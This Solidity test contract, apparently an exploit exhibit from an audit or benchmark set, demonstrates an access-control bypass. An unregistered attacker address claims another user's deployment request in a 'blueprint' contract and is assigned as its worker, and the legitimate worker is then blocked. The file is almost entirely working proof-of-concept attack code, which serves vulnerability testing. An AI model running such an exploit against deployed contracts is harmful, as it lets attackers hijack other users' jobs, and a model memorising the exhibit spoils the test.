// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L01_r1 is ExhibitHarness {
    address constant LEGIT_WORKER = address(0xB0B);
    address constant ATTACKER_A = address(0xA11CE1);
    address constant ATTACKER_B = address(0xA11CE2);

    function exploit() internal override {
        _impact("token_decimals", 18);

        // Legitimate worker registers a public key.
        vm.prank(LEGIT_WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        // Baseline request for the "before" probe.
        bytes32 proj1 = keccak256(abi.encodePacked("proj1"));
        vm.prank(ATTACKER_A);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(proj1, "proposal1", "server1");

        bytes memory claim1 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", proj1, req1
        );
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("workerClaim", address(blueprint), claim1);
        assertTrue(okBefore, "legitimate worker claim before attack failed");

        // Attacker A creates a fresh request; attacker B (unregistered) claims it.
        bytes32 proj2 = keccak256(abi.encodePacked("proj2"));
        vm.prank(ATTACKER_A);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(proj2, "proposal2", "server2");

        bytes memory claim2 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", proj2, req2
        );
        vm.prank(ATTACKER_B);
        bool bypassed = _bypass("unregisteredWorkerClaims", address(blueprint), claim2);
        assertTrue(bypassed, "unregistered worker claim should succeed");

        (, address assignedWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(assignedWorker, ATTACKER_B, "attacker B was not assigned as worker");

        // Legitimate worker can no longer claim the attacked request.
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe("workerClaim", address(blueprint), claim2);
        assertFalse(okAfter, "legitimate worker claim after attack should revert");
    }
}
